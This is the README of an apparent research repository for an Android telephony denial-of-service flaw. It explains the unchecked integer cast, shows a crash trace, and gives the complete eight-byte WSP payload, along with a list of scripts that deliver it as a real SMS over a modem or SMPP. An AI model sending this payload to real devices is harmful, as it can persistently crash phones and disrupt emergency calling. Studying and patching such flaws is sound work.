# CVE-2026-58882 — SMS of Death

Zero-click denial of service in Android's telephony stack. An eight-byte WSP payload, delivered as a port-addressed SMS, crashes `com.android.phone` and in some configurations keeps crashing it until the poisoned record is removed.

---

> ## ⚠ Laboratory use only
>
> This repository exists for **security research, defensive testing and education** on equipment you own or are explicitly authorised to test.
>
> **Any misuse is the sole responsibility of the person using it.** The author and this repository (`mm1389m`) accept no liability and are not affiliated with, responsible for, or endorsing any use of this code outside a controlled lab environment.
>
> Sending this payload to a device you do not own is illegal in most jurisdictions and can disrupt emergency calls.

---

## Overview

- **CVE:** CVE-2026-58882
- **Component:** `WapPushOverSms.decodeWapPdu()`, `frameworks/opt/telephony`
- **Root cause:** Unchecked narrowing of an unsigned WSP `uintvar` to a signed `int`
- **Impact:** Denial of service. No code execution, no privilege escalation
- **Disclosed:** 2026-10-29, Mark Blaszczyk
- **Fixed in:** AOSP `735d9672603fa206c4b43cb668c1aa273db70b97` (bug 517376969)
- **Patch level:** `2026-11-01`

## How it works

A WAP Push SMS addressed to port `2948` is processed by the telephony framework *before* any messaging application sees it. Nothing is displayed, nothing is tapped.

The decoder reads the WSP header length as an unsigned uintvar, then narrows it to a signed 32-bit int with no range check:

```java
int headerLength = (int) pduDecoder.getValue32();
byte[] header = new byte[headerLength];
```

The only catch clause in scope covers `ArrayIndexOutOfBoundsException`, so the `NegativeArraySizeException` escapes and kills the process:

```
FATAL EXCEPTION: main
Process: com.android.phone
java.lang.NegativeArraySizeException: -2147483648
    at ...WapPushOverSms.decodeWapPdu(...)
    at ...InboundSmsHandler.processMessagePart(...)
```

The malformed record survives in `content://sms/raw` and is replayed on every restart, which is what turns a single crash into a persistent one.

### The payload

```
01 06 88 80 80 80 00 BE
│  │  └─────────────┘  └─ 0xBE short-integer, application/vnd.wap.mms-message
│  │        └─ uintvar header length = 0x80000000
│  └─ PDU type: Push
└─ transaction id
```

`0x80000000` is `2147483648` unsigned, which becomes `-2147483648` after the narrowing cast.

## Contents

| File | Purpose |
|---|---|
| `wap_push_payload.py` | Build and decode the WSP Push PDU, boundary sweep |
| `SodRepro.java` | Reproduce the vulnerable and patched decode paths under the JVM |
| `sms_deliver.py` | Assemble a GSM 03.40 SMS-SUBMIT PDU, send via an AT modem |
| `smpp_send.py` | SMPP 3.4 `submit_sm` over a raw socket |
| `fake_smsc.py` | Loopback SMSC stub for testing the SMPP path |
| `sod_triage.py` | ADB: patch level check, crash watch, raw table recovery |
| `verify.sh` | Run the whole chain, sends nothing |

## Quick start

Nothing below sends traffic. Only the modem or SMPP path delivers a real message.

```bash
python3 wap_push_payload.py
python3 wap_push_payload.py --sweep
javac -d . SodRepro.java && java -Xmx256m SodRepro
python3 sms_deliver.py --dry-run --to +15551234567
PY=python3 bash verify.sh
```

## Requirements

- `python3`
- A JDK (`javac`, `java`)
- `pyserial` only for the AT modem path

## Scope and limits

**What this is not.** Not remote code execution. Not privilege escalation. No modem firmware compromise. The published proof of concept exercises a negative array length, not the out-of-bounds read that the CVE summary mentions.

**No software-only injection.** The port 2948 addressing has to arrive over the air from the network before the telephony framework handles it. Delivery therefore requires a modem with a SIM or a gateway speaking SMPP. `adb push`, fake broadcasts and local sockets do not reach this code path — anything claiming otherwise is a simulation.

**Not tested on physical hardware by the author.** The JVM reproduction and the PDU/SMPP toolchain were verified end to end; the modem path was exercised against a virtual serial port, not a physical radio.

## Documentation

| English | فارسی |
|---|---|
| [Technical writeup](docs/en/ANALYSIS.md) | [تحلیل فنی](docs/fa/ANALYSIS.md) |
| [Usage guide](docs/en/GUIDE.md) | [راهنمای استفاده](docs/fa/RAHNAMA.md) |

Both languages are complete translations of the same material, not summaries of each other.

## Disclaimer

This material is provided for lawful security research and defensive engineering only. You are responsible for complying with all applicable laws in your jurisdiction and for obtaining permission before testing any device you do not own. The author assumes no responsibility or liability for any damage, service disruption, or legal consequence resulting from the use or misuse of this code.
